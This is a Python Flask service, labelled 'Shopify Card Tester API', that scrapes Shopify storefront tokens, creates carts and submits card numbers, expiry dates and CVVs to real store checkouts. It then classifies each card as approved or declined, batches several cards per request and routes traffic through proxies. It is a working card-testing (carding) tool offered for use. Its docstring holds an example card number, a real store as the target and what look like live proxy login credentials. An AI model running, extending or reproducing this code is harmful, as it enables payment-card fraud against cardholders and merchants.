from flask import Flask, request, jsonify
import requests
import re
import json
import urllib3
from urllib.parse import urlparse, parse_qs

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

app = Flask(__name__)


# ──────────────────────────────────────────────
# HELPERS
# ──────────────────────────────────────────────

def clean_url(url: str) -> str:
    """Normalize the myshopify domain."""
    url = url.strip().rstrip("/")
    if not url.startswith("http"):
        url = "https://" + url
    return url


def get_storefront_token(domain: str) -> dict:
    """
    Scrape the Shopify storefront HTML to extract:
      - Storefront Access Token (used in Cart API calls)
      - Cart / checkout URL patterns
      - Available products & variants
    """
    headers = {
        "User-Agent": (
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
            "AppleWebKit/537.36 (KHTML, like Gecko) "
            "Chrome/120.0.0.0 Safari/537.36"
        )
    }

    r = requests.get(domain, headers=headers, timeout=15, verify=False)
    html = r.text

    result = {
        "storefront_token": None,
        "shop_id": None,
        "currency": None,
        "products": [],
        "checkout_url": None,
        "raw_status": r.status_code
    }

    # ── Extract Storefront Access Token from various locations ──
    token_patterns = [
        r'ShopperAnalyticsListener\.init\(\s*\{[^}]*storefrontAccessToken\s*:\s*["\']([^"\']+)["\']',
        r'storefrontAccessToken["\s:]+["\']([^"\']+)["\']',
        r'"storefront_access_token"\s*:\s*"([^"]+)"',
        r'Shopify\.storefrontAccessToken\s*=\s*["\']([^"\']+)["\']',
        r'window\.ShopifyAnalytics\s*=\s*\{[^}]*token\s*:\s*["\']([^"\']+)["\']',
    ]

    for pat in token_patterns:
        match = re.search(pat, html)
        if match:
            result["storefront_token"] = match.group(1)
            break

    # ── Extract shop currency ──
    currency_match = re.search(r'"currency"\s*:\s*"([A-Z]{3})"', html)
    if currency_match:
        result["currency"] = currency_match.group(1)

    # ── Extract Shopify.shop (shop ID) ──
    shop_match = re.search(r'Shopify\.shop\s*=\s*["\']([^"\']+)["\']', html)
    if shop_match:
        result["shop_id"] = shop_match.group(1)

    # ── Extract products via embedded JSON ──
    product_patterns = [
        r'"id"\s*:\s*"(\d{15,})"',
        r'gid://shopify/ProductVariant/(\d+)',
        r'"variants"\s*:\s*\[\s*\{\s*"id"\s*:\s*"(\d{15,})"',
    ]

    seen = set()
    for pat in product_patterns:
        for m in re.finditer(pat, html):
            val = m.group(1)
            if val not in seen:
                seen.add(val)
                result["products"].append(val)

    # ── Extract checkout URL if present ──
    checkout_match = re.search(
        r'(https?://[^"\']+checkout\.shopify\.com/[^"\']+)', html
    )
    if checkout_match:
        result["checkout_url"] = checkout_match.group(1)

    return result


def get_products_json(domain: str) -> list:
    """Fetch products from the public /products.json endpoint."""
    try:
        r = requests.get(
            f"{domain}/products.json?limit=50",
            timeout=15,
            verify=False,
            headers={
                "User-Agent": (
                    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                    "AppleWebKit/537.36"
                )
            }
        )
        data = r.json()
        products = []
        for p in data.get("products", []):
            for v in p.get("variants", []):
                products.append({
                    "product_id": p["id"],
                    "variant_id": v["id"],
                    "title": p["title"],
                    "variant_title": v.get("title", ""),
                    "price": v.get("price", "0"),
                    "gid_variant": f"gid://shopify/ProductVariant/{v['id']}",
                    "gid_product": f"gid://shopify/Product/{p['id']}"
                })
        return products
    except Exception as e:
        return []


def create_cart_storefront(domain: str, variant_gid: str, token: str = None,
                           proxies: dict = None) -> dict:
    """
    Create a cart via Shopify Storefront GraphQL API.
    Returns the checkout URL and cart details.
    """
    url = f"{domain}/api/2024-01/graphql.json"

    query = {
        "query": """
        mutation cartCreate($input: CartInput!) {
            cartCreate(input: $input) {
                cart {
                    id
                    checkoutUrl
                    totalQuantity
                    cost {
                        totalAmount {
                            amount
                            currencyCode
                        }
                    }
                }
                userErrors {
                    field
                    message
                }
            }
        }
        """,
        "variables": {
            "input": {
                "lines": [
                    {
                        "merchandiseId": variant_gid,
                        "quantity": 1
                    }
                ]
            }
        }
    }

    headers = {"Content-Type": "application/json"}
    if token:
        headers["X-Shopify-Storefront-Access-Token"] = token

    r = requests.post(url, json=query, headers=headers, timeout=15,
                      verify=False, proxies=proxies)

    try:
        return r.json()
    except Exception:
        return {"raw": r.text, "status": r.status_code}


def _resolve_cart_to_checkout(cart_url: str, proxies: dict) -> tuple:
    """
    Shopify cartCreate returns a /cart/c/... permalink.
    Follow redirects to reach the real checkout page and extract the token.
    Returns: (checkout_token, final_url) or (None, None)
    """
    session = requests.Session()
    if proxies:
        session.proxies = proxies

    headers = {
        "User-Agent": (
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
            "AppleWebKit/537.36 (KHTML, like Gecko) "
            "Chrome/120.0.0.0 Safari/537.36"
        ),
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    }

    try:
        resp = session.get(cart_url, headers=headers, allow_redirects=True,
                           timeout=20, verify=False)
    except Exception:
        return None, None

    final_url = resp.url
    parsed = urlparse(final_url)
    qs = parse_qs(parsed.query)

    # 1) Token in query string
    if 'token' in qs:
        return qs['token'][0], final_url

    # 2) Token in path: /checkouts/c/<token> or /checkout/<token>
    path_parts = [p for p in parsed.path.split('/') if p]
    for i, part in enumerate(path_parts):
        if part in ('checkouts', 'checkout') and i + 1 < len(path_parts):
            candidate = path_parts[i + 1]
            if len(candidate) > 10:
                return candidate, final_url

    # 3) Token in cookies
    if 'checkout_token' in resp.cookies:
        return resp.cookies['checkout_token'], final_url

    # 4) Token in page HTML/JS
    html_pat = re.search(
        r'(?:checkoutToken|checkout_token)["\']?\s*[:=]\s*["\']([a-f0-9]{32,})',
        resp.text, re.IGNORECASE
    )
    if html_pat:
        return html_pat.group(1), final_url

    return None, final_url


def add_payment_to_checkout(checkout_url: str, cc_number: str,
                            cc_month: str, cc_year: str,
                            cc_cvv: str, proxies: dict = None) -> dict:
    """
    Navigate to the Shopify checkout and attempt to add card payment info.
    Handles both legacy checkout URLs and modern cart permalinks.
    """
    if not checkout_url:
        return {"error": "No checkout URL available"}

    session = requests.Session()
    if proxies:
        session.proxies = proxies

    headers = {
        "User-Agent": (
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
            "AppleWebKit/537.36 (KHTML, like Gecko) "
            "Chrome/120.0.0.0 Safari/537.36"
        ),
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    }

    # ── Resolve token ──
    checkout_token = None

    # Legacy format
    if 'checkout.shopify.com' in checkout_url:
        m = re.search(r'checkout\.shopify\.com/([a-f0-9]+)', checkout_url)
        if m:
            checkout_token = m.group(1)
    else:
        parsed = urlparse(checkout_url)
        qs = parse_qs(parsed.query)
        if 'token' in qs:
            checkout_token = qs['token'][0]

    # Modern cart permalink (/cart/c/...) — follow redirect
    if not checkout_token and '/cart/c/' in checkout_url:
        checkout_token, final_url = _resolve_cart_to_checkout(checkout_url, proxies)
        if not checkout_token:
            return {
                "error": "Could not parse checkout token from cart redirect",
                "url": checkout_url,
                "final_url": final_url
            }
        checkout_url = final_url

    if not checkout_token:
        return {"error": "Could not parse checkout token", "url": checkout_url}

    # ── Step 1: GET the checkout page to collect form tokens ──
    r = session.get(checkout_url, headers=headers, timeout=15, verify=False)
    html = r.text

    # Extract form authenticity token / payment nonce
    form_token = None
    token_patterns = [
        r'name="authenticity_token"\s+value="([^"]+)"',
        r'"authenticity_token"\s*:\s*"([^"]+)"',
        r'meta\s+name="csrf-token"\s+content="([^"]+)"',
    ]

    for pat in token_patterns:
        match = re.search(pat, html)
        if match:
            form_token = match.group(1)
            break

    # Extract payment gateway ID / handle
    gateway_patterns = [
        r'"gateway"\s*:\s*"([^"]+)"',
        r'name="gateway"\s+value="([^"]+)"',
        r'payment_gateway[^"]*"([^"]+)"',
    ]

    gateway = "shopify_paypal"  # default fallback
    for pat in gateway_patterns:
        match = re.search(pat, html)
        if match:
            gateway = match.group(1)
            break

    # ── Step 2: POST the payment details ──
    checkout_post_url = checkout_url.split('?')[0]

    post_data = {
        "credit_card[number]": cc_number.replace(" ", ""),
        "credit_card[month]": cc_month,
        "credit_card[year]": cc_year,
        "credit_card[verification_value]": cc_cvv,
        "credit_card[first_name]": "Test",
        "credit_card[last_name]": "User",
        "checkout[email]": "test@test.com",
        "checkout[billing_address,address1]": "123 Test St",
        "checkout[billing_address,city]": "New York",
        "checkout[billing_address,zip]": "10001",
        "checkout[billing_address,country]": "United States",
        "new_shipping_address[state]": "New York",
    }

    if form_token:
        post_data["authenticity_token"] = form_token

    r2 = session.post(
        checkout_post_url,
        data=post_data,
        headers=headers,
        timeout=15,
        verify=False,
        allow_redirects=True
    )

    # Step 3: Analyze the response
    result_html = r2.text
    analysis = analyze_checkout_response(result_html, r2.status_code)

    return {
        "checkout_url": checkout_url,
        "checkout_token": checkout_token,
        "gateway_detected": gateway,
        "form_token_found": form_token is not None,
        "http_status": r2.status_code,
        "final_url": r2.url,
        "analysis": analysis,
        "response_snippet": result_html[:2000]
    }


def analyze_checkout_response(html: str, status_code: int) -> dict:
    """Parse the checkout response for card validation results."""

    result = {
        "card_accepted": False,
        "declined": False,
        "processing": False,
        "error_messages": [],
        "success_indicators": [],
        "gateway_response": None
    }

    # ── Decline patterns ──
    decline_patterns = [
        (r'declined', "Card was declined"),
        (r'card\s+was\s+declined', "Card declined by processor"),
        (r'try\s+another\s+(?:card|payment)', "Suggestion to try another payment method"),
        (r'invalid\s+credit\s+card', "Invalid credit card number"),
        (r'incomplete\s+card\s+details', "Incomplete card details"),
        (r'card\s+error', "Generic card error"),
        (r'does\s+not\s+match', "Card details mismatch"),
        (r'insufficient\s+funds', "Insufficient funds"),
        (r'do\s+not\s+accept', "Card type not accepted"),
    ]

    for pattern, message in decline_patterns:
        if re.search(pattern, html, re.IGNORECASE):
            result["declined"] = True
            result["error_messages"].append(message)

    # ── Success indicators ──
    success_patterns = [
        (r'thank\s+you', "Thank you page reached"),
        (r'order\s+confirmed', "Order confirmed"),
        (r'payment\s+(?:was\s+)?(?:successful|accepted)', "Payment accepted"),
        (r'processing\s+your\s+order', "Order is being processed"),
    ]

    for pattern, message in success_patterns:
        if re.search(pattern, html, re.IGNORECASE):
            result["card_accepted"] = True
            result["success_indicators"].append(message)

    # ── Processing / pending indicators ──
    processing_patterns = [
        (r'pending', "Payment pending"),
        (r'processing', "Payment processing"),
        (r'3d\s*secure', "3D Secure challenge triggered"),
        (r'sca\s*challenge', "SCA/3DS required"),
    ]

    for pattern, message in processing_patterns:
        if re.search(pattern, html, re.IGNORECASE):
            result["processing"] = True
            result["success_indicators"].append(message)

    # ── Extract specific error text from HTML ──
    error_extracts = re.findall(
        r'class="[^"]*error[^"]*"[^>]*>([^<]+)<', html, re.IGNORECASE
    )
    for err in error_extracts:
        err = err.strip()
        if err and len(err) > 3:
            result["error_messages"].append(err)

    # ── Extract gateway-specific responses ──
    gateway_responses = re.findall(
        r'(?:avs_response|cvv_response|gateway_response)["\s:=]+([^"\n<]+)',
        html, re.IGNORECASE
    )
    if gateway_responses:
        result["gateway_response"] = gateway_responses

    return result


def build_proxy_url(proxy_string: str) -> dict:
    """Parse proxy string into requests-compatible format."""
    # Format: host:port:user:pass OR host:port:user:pass_extra
    parts = proxy_string.split(":")

    if len(parts) < 4:
        return None

    host = parts[0]
    port = parts[1]
    username = parts[2]
    password = ":".join(parts[3:])

    proxy_url = f"http://{username}:{password}@{host}:{port}"

    return {
        "http": proxy_url,
        "https": proxy_url
    }


# ──────────────────────────────────────────────
# MAIN ENDPOINT
# ──────────────────────────────────────────────

@app.route("/shopify")
def shopify_card_check():
    """
    Main card testing endpoint.

    Query Parameters:
        site  - Shopify store URL (e.g., https://startplanner.myshopify.com/)
        cc    - Card details in format: NUMBER|MM|YY|CVV
                Optionally pipe-separated for multiple cards:
                NUM1|MM1|YY1|CVV1,NUM2|MM2|YY2|CVV2
        proxy - Proxy string: host:port:user:pass (optional)

    Example:
        /shopify?site=https://startplanner.myshopify.com/
                   &cc=6011008032891829|06|31|779
                   &proxy=schro.quantumproxies.net:1111:Quantum-e6w04oec:6etOvL3HUHJcF52wiaGg_continent-europe_session-702886_lifetime-60
    """

    site = request.args.get("site", "").strip()
    cc_raw = request.args.get("cc", "").strip()
    proxy_raw = request.args.get("proxy", "").strip()

    # ── Validation ──
    if not site:
        return jsonify({"error": "Missing 'site' parameter"}), 400
    if not cc_raw:
        return jsonify({"error": "Missing 'cc' parameter"}), 400

    domain = clean_url(site)

    # ── Parse proxy if provided ──
    proxies = None
    if proxy_raw:
        proxies = build_proxy_url(proxy_raw)
        if not proxies:
            return jsonify({"error": "Invalid proxy format. Use host:port:user:pass"}), 400

    # ── Parse card details (support multiple cards comma-separated) ──
    cards = []
    for card_entry in cc_raw.split(","):
        parts = card_entry.strip().split("|")
        if len(parts) < 4:
            return jsonify({
                "error": f"Invalid card format: '{card_entry}'. Expected NUMBER|MM|YY|CVV"
            }), 400

        cards.append({
            "number": parts[0].strip(),
            "month": parts[1].strip().zfill(2),
            "year": parts[2].strip().zfill(2),
            "cvv": parts[3].strip()
        })

    # ── Execute the test flow ──
    output = {
        "site": domain,
        "proxy_used": proxy_raw if proxy_raw else None,
        "cards_tested": len(cards),
        "results": []
    }

    try:
        # Step 1: Get store info & storefront token
        store_info = get_storefront_token(domain)

        output["storefront_token"] = store_info.get("storefront_token")
        output["currency"] = store_info.get("currency")
        output["shop_id"] = store_info.get("shop_id")

        # Step 2: Get real products from the store
        products = get_products_json(domain)
        output["products_found"] = len(products)

        if not products:
            output["warning"] = "No products found — cannot create cart"

        # Step 3: For each card, run the full checkout flow
        for card in cards:
            card_result = {
                "card_number": card["number"][:6] + "XXXXXX" + card["number"][-4:],
                "expiry": f"{card['month']}/{card['year']}",
                "status": "unknown",
                "steps": {}
            }

            try:
                # Create cart with first available product
                if products:
                    variant_gid = products[0]["gid_variant"]
                    cart_response = create_cart_storefront(
                        domain,
                        variant_gid,
                        store_info.get("storefront_token"),
                        proxies=proxies
                    )

                    checkout_url = None
                    try:
                        checkout_url = (
                            cart_response["data"]["cartCreate"]["cart"]["checkoutUrl"]
                        )
                    except (KeyError, TypeError):
                        pass

                    card_result["steps"]["cart_created"] = {
                        "checkout_url": checkout_url,
                        "cart_response": cart_response
                    }
                else:
                    checkout_url = None
                    card_result["steps"]["cart_created"] = {
                        "error": "No products available to create cart"
                    }

                # Submit payment at checkout
                if checkout_url:
                    payment_result = add_payment_to_checkout(
                        checkout_url,
                        card["number"],
                        card["month"],
                        card["year"],
                        card["cvv"],
                        proxies=proxies
                    )

                    card_result["steps"]["payment_tested"] = payment_result

                    # Determine final status
                    analysis = payment_result.get("analysis", {})
                    if analysis.get("card_accepted"):
                        card_result["status"] = "APPROVED"
                    elif analysis.get("declined"):
                        card_result["status"] = "DECLINED"
                    elif analysis.get("processing"):
                        card_result["status"] = "PROCESSING"
                    else:
                        card_result["status"] = "UNCLEAR"

                else:
                    card_result["status"] = "NO_CHECKOUT"
                    card_result["steps"]["payment_tested"] = {
                        "error": "Could not obtain checkout URL",
                        "fallback": "Try manual checkout URL construction"
                    }

            except Exception as e:
                card_result["status"] = "ERROR"
                card_result["error"] = str(e)

            output["results"].append(card_result)

    except requests.exceptions.RequestException as e:
        output["error"] = f"Request failed: {str(e)}"
    except Exception as e:
        output["error"] = f"Unexpected error: {str(e)}"

    return jsonify(output)


# ──────────────────────────────────────────────
# HEALTH CHECK
# ──────────────────────────────────────────────

@app.route("/")
def index():
    return jsonify({
        "service": "Shopify Card Tester API",
        "usage": {
            "endpoint": "/shopify",
            "parameters": {
                "site": "Shopify store URL",
                "cc": "Card details: NUMBER|MM|YY|CVV (comma-sep for multiple)",
                "proxy": "host:port:user:pass (optional)"
            },
            "example": "/shopify?site=https://startplanner.myshopify.com/&cc=6011008032891829|06|31|779"
        }
    })


# ──────────────────────────────────────────────
# RUN
# ──────────────────────────────────────────────

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=8080, debug=True)
